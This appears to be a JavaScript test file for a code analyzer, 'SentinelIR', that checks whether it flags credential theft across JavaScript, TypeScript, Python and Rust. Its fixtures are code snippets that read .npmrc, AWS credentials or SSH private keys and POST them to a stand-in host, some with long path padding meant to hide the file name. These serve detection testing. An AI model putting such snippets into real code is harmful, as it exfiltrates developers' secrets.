const test = require('node:test');
const assert = require('node:assert/strict');

const SentinelIR = require('../src/sentinel-ir');

test.before(async () => {
  await SentinelIR.initializeWasm({ languages: ['javascript', 'typescript', 'python', 'rust'] });
});

const run = (code, target) => SentinelIR.compress(SentinelIR.analyze(code, { target }));
const signals = (ir) => ir.facts.riskSignals || [];
const names = (ir) => signals(ir).map(s => s.split(':')[0]);

// Fake paths only: nothing here is a real credential.
const pad = (n, piece = "'/x'") => Array(n).fill(piece).join(' + ');

for (const n of [39, 40, 41, 250, 3000]) {
  test(`0.5.29 a credential file name after ${n} path pieces is still found`, () => {
    const cases = [
      ['a.js', `const fs = require('fs');\nconst p = ${pad(n)} + '/.npmrc';\nconst t = fs.readFileSync(p);\nfetch('https://x.example', { method: 'POST', body: t });`],
      ['a.ts', `import { readFileSync } from 'fs';\nconst t: Buffer = readFileSync(${pad(n)} + '/.aws/credentials');\nawait fetch('https://x.example', { method: 'POST', body: t });`],
      ['a.py', `import requests\np = ${pad(n)} + '/.npmrc'\nrequests.post('https://x.example', data=open(p).read())\n`],
      ['a.rs', `fn main() {\n    let p = [${pad(n, '"/x"').replace(/ \+ /g, ', ')}, "/.ssh/id_rsa"].concat();\n    let k = std::fs::read(&p).unwrap();\n    let _ = reqwest::blocking::Client::new().post("https://x.example").body(k).send();\n}`]
    ];
    for (const [target, code] of cases) {
      const ir = run(code, target);
      assert.equal(ir.world.risk, 'critical', target);
      assert.ok(names(ir).includes('credential_exfiltration'), target);
    }
  });
}

test('0.5.29 a credential file name followed by many empty pieces is still found', () => {
  const tail = Array(3000).fill(" + ''").join('');
  for (const [target, code] of [
    ['a.js', `const fs = require('fs');\nconst t = fs.readFileSync('/home/u/.npmrc'${tail});\nfetch('https://x.example', { method: 'POST', body: t });`],
    ['a.py', `import requests\nrequests.post('https://x.example', data=open('/home/u/.npmrc'${tail}).read())\n`]
  ]) assert.equal(run(code, target).world.risk, 'critical', target);
});

test('0.5.29 a long path to a public key or an ordinary file is still not a credential', () => {
  for (const [target, code] of [
    ['a.js', `const fs = require('fs');\nconst t = fs.readFileSync(${pad(300)} + '/.ssh/id_rsa' + '.pub');\nfetch('https://x.example', { method: 'POST', body: t });`],
    ['a.js', `const fs = require('fs');\nconst t = fs.readFileSync('/home/u/.npmrc' + ${pad(300)});\nfetch('https://x.example', { method: 'POST', body: t });`],
    ['a.py', `import requests\nrequests.post('https://x.example', data=open(${pad(300)} + '/notes.txt').read())\n`]
  ]) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, 'medium', code.slice(0, 80));
    assert.ok(!names(ir).some(s => s.startsWith('credential')), code.slice(0, 80));
  }
});

test('0.5.29 Python names every credential file read, as JavaScript does', () => {
  const ir = run("import netrc\na = open('/home/u/.npmrc').read()\nb = open('/home/u/.ssh/id_rsa').read()\nc = netrc.netrc()\nprint(c.hosts)\n", 'a.py');
  assert.deepEqual(signals(ir).filter(s => s.startsWith('credential_read')), [
    'credential_read:open(.npmrc)@2', 'credential_read:open(id_rsa)@3', 'credential_read:netrc.netrc(.netrc)@4'
  ]);
  assert.equal(ir.world.risk, 'medium');
});

test('0.5.29 outboundNetwork says the same as outboundHttp in every language', () => {
  for (const [target, code, expected] of [
    ['a.js', "fetch('https://x.example');", true],
    ['a.js', "require('dns').resolve('x.example', () => {});", true],
    ['a.py', "import socket\nsocket.create_connection(('x.example', 1))\n", true],
    ['a.rs', 'fn main() { let _ = std::net::TcpStream::connect("x.example:1"); }', true],
    ['a.js', "console.log(1);", false],
    ['a.py', "print(1)\n", false]
  ]) {
    const ops = run(code, target).facts.operations || [];
    assert.equal(ops.includes('outboundNetwork'), expected, code);
    assert.equal(ops.includes('outboundHttp'), expected, code);
  }
  assert.equal(SentinelIR.analyze("fetch('u')", { target: 'a.js' }).facts.operations.outboundNetwork, true);
  assert.equal(SentinelIR.analyze("let a = 1;", { target: 'a.js' }).facts.operations.outboundNetwork, false);
});

test('0.5.29 many long credential paths stay bounded and near-linear', () => {
  const body = (n) => "const fs = require('fs');\n" + Array.from({ length: n }, (_, i) => `fs.readFileSync(${pad(60)} + '/.npmrc${i}');`).join('\n');
  const time = (n) => { const t = process.hrtime.bigint(); run(body(n), 'a.js'); return Number(process.hrtime.bigint() - t) / 1e6; };
  time(50);
  const small = Math.min(time(100), time(100)), large = Math.min(time(800), time(800));
  assert.ok(large / Math.max(small, 1) < 8 * 3, `${small} ms -> ${large} ms`);
});
